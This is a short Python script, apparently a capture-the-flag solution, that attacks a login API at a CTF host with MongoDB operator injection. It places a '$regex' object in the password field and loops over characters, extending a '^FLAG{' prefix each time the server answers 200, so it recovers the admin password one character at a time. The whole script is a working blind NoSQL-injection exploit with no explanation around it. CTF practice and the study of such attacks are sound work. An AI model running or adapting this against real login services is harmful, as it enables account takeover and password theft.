import requests
import string

password = "^FLAG{"
directory = string.ascii_letters + string.digits + "_-}"


while True:
    for ch in directory:
        res = requests.post(
            "https://login-mongo.ctftime.uk/api/login",
            json =
            {
                "username": "admin",
                "password":
                {
                    "$regex": password + ch
                }
            }
        )
        if res.status_code == 200:
            password += ch
            print(password)

            if ch == '}':
                exit()

            break